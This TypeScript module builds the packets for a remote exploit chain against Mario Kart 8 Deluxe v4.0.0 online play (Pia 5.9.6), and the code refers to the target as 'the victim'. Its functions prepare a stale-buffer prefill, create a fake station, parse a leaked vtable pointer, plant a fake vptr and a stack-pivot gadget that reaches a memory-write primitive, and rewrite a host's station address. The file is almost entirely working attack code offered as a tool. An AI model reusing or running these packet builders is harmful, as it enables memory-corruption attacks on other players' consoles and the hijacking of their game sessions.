/**
 * MK8DX v4.0.0 / Pia 5.9.6 packet builders for the encrypted Chain A, N-1 and
 * K-1 stages (the base used by the v4.0.1 profile, which only re-provides
 * profile-defaulted entry points). Pure buffer manipulation only; no sockets
 * or timers in this module.
 */

import { TYPE2_MAGIC } from "../../core/constants.ts";
import { checkU64 } from "../../core/check.ts";
import { parseIpv4 } from "../../core/ipv4.ts";
import { parseProtocolMessage, protoHeader, type WValues } from "../../core/wire.ts";
import type { VersionProfile } from "../types.ts";
import { V400_PROFILE } from "./profile.ts";

/**
 * Chain A stale plaintext prefill (raw_len 0x5c0). The victim rejects type-1
 * transport, but the rejected datagram leaves stale bytes in the Packet buffer.
 * bytes 0x5b8..0x5bd = source IPv4 (BE) || source port (BE)
 */
export function buildChainAPrefill(sourceIp: string, sourcePort: number): Buffer {
  if (!Number.isInteger(sourcePort) || sourcePort < 0 || sourcePort > 0xffff) {
    throw new RangeError(`Source port out of range: ${sourcePort}`);
  }
  const prefill = Buffer.alloc(0x5c0);
  TYPE2_MAGIC.copy(prefill, 0);
  prefill[4] = 1;
  prefill[5] = 0;
  parseIpv4(sourceIp).copy(prefill, 0x5b8);
  prefill.writeUInt16BE(sourcePort, 0x5bc);
  return prefill;
}

/**
 * Chain A fake-station creation payload (0x590 bytes, raw_len 0x5b4).
 * Dummy StationProtocol type 3 at o=0, L=0x530; target StationProtocol type 1
 * at o=0x548, L=0x30.
 */
export function buildChainACreationPayload(w: WValues, sourceIp: string, sourcePort: number): Buffer {
  const payload = Buffer.alloc(0x590);
  protoHeader(0x530, 0x1400).copy(payload, 0);
  payload[0x18] = 3;
  protoHeader(0x30, 0x1400).copy(payload, 0x548);
  const body = Buffer.alloc(0x30);
  body[0] = 1;
  body[1] = 0;
  body[2] = 8;
  body[3] = 0;
  body.writeBigUInt64BE(checkU64(w.w20, "W20"), 4);
  parseIpv4(sourceIp).copy(body, 0x11);
  body.writeUInt16BE(sourcePort, 0x15);
  body.writeBigUInt64BE(0x1122334455667788n, 0x17);
  body.writeUInt32BE(0, 0x1f);
  body.writeUInt32BE(0x11223344, 0x23);
  body.copy(payload, 0x560);
  return payload;
}

/** Chain A StationProtocol type 7 (state 4 -> 5), payload length 0x50. */
export function buildChainAType7Payload(w: WValues): Buffer {
  const body = Buffer.alloc(0x38);
  body[0] = 7;
  body[1] = 0;
  body[4] = 0;
  body.writeBigUInt64BE(checkU64(w.w20, "W20"), 5);
  body.writeUInt32BE(w.w28 >>> 0, 0x0d);
  Buffer.from("0_0_0\0", "ascii").copy(body, 0x11);
  body[0x36] = 0;
  body[0x37] = 0;
  return Buffer.concat([protoHeader(0x38, 0x1400), body]);
}

/** Chain A MeshProtocol type 1 join, payload length 0x20. */
export function buildChainAMeshJoinPayload(): Buffer {
  const body = Buffer.alloc(8);
  body[0] = 1;
  body[1] = 0xfd;
  return Buffer.concat([protoHeader(8, 0x1800), body]);
}

export function parseJoinResponseLeak(plaintext: Buffer): { vptr: bigint } | null {
  const parsed = parseProtocolMessage(plaintext);
  if (!parsed || parsed.proto !== 0x1800 || parsed.body.length < 0xa0) {
    return null;
  }
  const vptr = parsed.body.readBigUInt64LE(0x93);
  return { vptr };
}

function wrapN1Body(body: Buffer): Buffer {
  const packet = Buffer.alloc(5 + 0x512);
  packet[0] = 1;
  packet.writeUInt32BE(0x512, 1);
  body.copy(packet, 5);
  return packet;
}

/** Legacy N-1 plaintext browse bypass packet for UDP :30000 (length 0x517); not used by default clean-display flow. */
export function buildN1Packet(mainBase: bigint, profile: VersionProfile = V400_PROFILE): Buffer {
  checkU64(mainBase, "mainBase");
  const body = Buffer.alloc(0x512);
  body.writeBigUInt64LE(checkU64(mainBase + BigInt(profile.offsets.fakeVptrV), "fake vptr"), 0x5e);
  body.writeBigUInt64LE(checkU64(mainBase + BigInt(profile.offsets.pivotMovSpX1), "pivot"), 0x8e);
  body.writeBigUInt64LE(0n, 0x96);
  body[0xa6] = 0;
  return wrapN1Body(body);
}

export type V4DisplayRoundKind = "W3" | "F0" | "F1" | "F2";

export interface V4DisplayN1Input {
  mainBase: bigint;
  profile: VersionProfile;
  kind: V4DisplayRoundKind;
  scratchAbs: bigint;
  /** Writer dest pointers in record order: [] F0, [dest0] F1, [dest0,dest1] F2, [d0,d1,d2] W3. */
  dests: bigint[];
}

/**
 * V4 clean-display N-1 grid staging round packet (agent313 §2.2/§2.3,
 * length 0x517, same framing as buildN1Packet). Wire body offsets:
 *  - record_i base = 0x5e + 0x78*i: V@+0, target@+0x30, x9@+0x38, byte@+0x48
 *  - display record d: fn@(0x6e+0x78*d)=ShowApplicationError, arg@(0x76+0x78*d)=scratch S,
 *    target@(0x8e+0x78*d)=callTrampoline
 *  - writer record dest pointer: wire 0x5e + (k_i + 0x90), where x0=grid+k_i via x9=2*(k_i-r_i):
 *    W3/F2 rec0 k=0 -> 0xee; W3/F2 rec1 k=0x10 -> 0xfe; F1 rec0 k=0x10 -> 0xfe;
 *    W3 rec2 k=0x70 -> 0x15e.
 */
export function buildN1SurvivableDisplayPacket(input: V4DisplayN1Input): Buffer {
  const { mainBase, profile, kind, scratchAbs } = input;
  checkU64(mainBase, "mainBase");
  const S = checkU64(scratchAbs, "display scratch");
  const blockWrite32Rel = profile.offsets.blockWrite32;
  const callTrampolineRel = profile.offsets.callTrampoline;
  if (blockWrite32Rel === undefined) {
    throw new Error(`Profile ${profile.id} does not define required offset blockWrite32`);
  }
  if (callTrampolineRel === undefined) {
    throw new Error(`Profile ${profile.id} does not define required offset callTrampoline`);
  }
  const V = checkU64(mainBase + BigInt(profile.offsets.fakeVptrV), "fake vptr");
  const BLK32 = checkU64(mainBase + BigInt(blockWrite32Rel), "blockWrite32");
  const TRAMP = checkU64(mainBase + BigInt(callTrampolineRel), "callTrampoline");
  const SHOWAPP = checkU64(mainBase + BigInt(profile.offsets.showApplicationError), "ShowApplicationError");
  const body = Buffer.alloc(0x512);

  const writeCommon = (record: number, target: bigint, x9: bigint): void => {
    const r = 0x78 * record;
    body.writeBigUInt64LE(V, 0x5e + r);
    body.writeBigUInt64LE(target, 0x8e + r);
    body.writeBigUInt64LE(x9, 0x96 + r);
    body[0xa6 + r] = 0;
  };
  const writeDest = (k: number, dest: bigint): void => {
    body.writeBigUInt64LE(checkU64(dest, "display chunk dest"), 0x5e + k + 0x90);
  };
  const writeDisplay = (record: number): void => {
    const r = 0x78 * record;
    body.writeBigUInt64LE(SHOWAPP, 0x6e + r);
    body.writeBigUInt64LE(S, 0x76 + r);
    writeCommon(record, TRAMP, 0n);
  };
  const writeWriter = (record: number, x9: bigint, k: number, dest: bigint): void => {
    writeCommon(record, BLK32, x9);
    writeDest(k, dest);
  };

  const X9_M10 = 0xffffffffffffff30n; // -0xd0 >> 1 = -0x68 -> grid+0x10 from record1
  const X9_M70 = 0xffffffffffffff00n; // -0x100 >> 1 = -0x80 -> grid+0x70 from record2

  if (kind === "W3") {
    if (input.dests.length !== 3) throw new RangeError("W3 N-1 display round requires 3 writer dests");
    writeWriter(0, 0n, 0, input.dests[0]);
    writeWriter(1, X9_M10, 0x10, input.dests[1]);
    writeWriter(2, X9_M70, 0x70, input.dests[2]);
  } else if (kind === "F0") {
    if (input.dests.length !== 0) throw new RangeError("F0 N-1 display round takes no writer dests");
    writeDisplay(0);
  } else if (kind === "F1") {
    if (input.dests.length !== 1) throw new RangeError("F1 N-1 display round requires 1 writer dest");
    writeWriter(0, 0x20n, 0x10, input.dests[0]);
    writeDisplay(1);
  } else if (kind === "F2") {
    if (input.dests.length !== 2) throw new RangeError("F2 N-1 display round requires 2 writer dests");
    writeWriter(0, 0n, 0, input.dests[0]);
    writeWriter(1, X9_M10, 0x10, input.dests[1]);
    writeDisplay(2);
  } else {
    throw new RangeError(`Unknown V4 display round kind: ${String(kind)}`);
  }
  return wrapN1Body(body);
}

export const buildN1DisplayPacket = buildN1SurvivableDisplayPacket;

function writeStationConnectionRecord(
  record: Buffer,
  baseOffset: number,
  sourceIp: string,
  options: {
    firstPort: number;
    key: bigint;
    fieldB: number;
    fieldC: number;
    secondPort: number;
  }
): void {
  const ip = parseIpv4(sourceIp);
  ip.copy(record, baseOffset + 0x00);
  record.writeUInt16BE(options.firstPort, baseOffset + 0x04);
  record.writeBigUInt64BE(checkU64(options.key, "station key"), baseOffset + 0x06);
  record.writeUInt32BE(options.fieldB >>> 0, baseOffset + 0x0e);
  record.writeUInt32BE(options.fieldC >>> 0, baseOffset + 0x12);
  // bytes +0x16..+0x1c stay zero
  ip.copy(record, baseOffset + 0x1d);
  record.writeUInt16BE(options.secondPort, baseOffset + 0x21);
}

/**
 * K-1 StationProtocol type 1 host-station-address rewrite body (length 0x57).
 * body[3]=1 selects host token auth (UID=W20, token=W28); record field C=W2c
 * selects the host station for the address rewrite to the transport source B.
 */
export function buildK1Payload(w: WValues, sourceIp: string): Buffer {
  const body = Buffer.alloc(0x57);
  body[0] = 1;
  body[1] = 0;
  body[2] = 8;
  body[3] = 1;
  body.writeBigUInt64BE(checkU64(w.w20, "W20"), 4);
  body.writeUInt32BE(w.w28 >>> 0, 0x0c);
  body[0x10] = 0;
  const record = Buffer.alloc(0x46);
  writeStationConnectionRecord(record, 0x00, sourceIp, {
    firstPort: 20000,
    key: 0x8877665544332211n,
    fieldB: 0,
    fieldC: w.w2c,
    secondPort: 20001
  });
  writeStationConnectionRecord(record, 0x23, sourceIp, {
    firstPort: 20002,
    key: 0x1111222233334444n,
    fieldB: 0,
    fieldC: 0x22223344,
    secondPort: 20003
  });
  record.copy(body, 0x11);
  return Buffer.concat([protoHeader(0x57, 0x1400), body]);
}
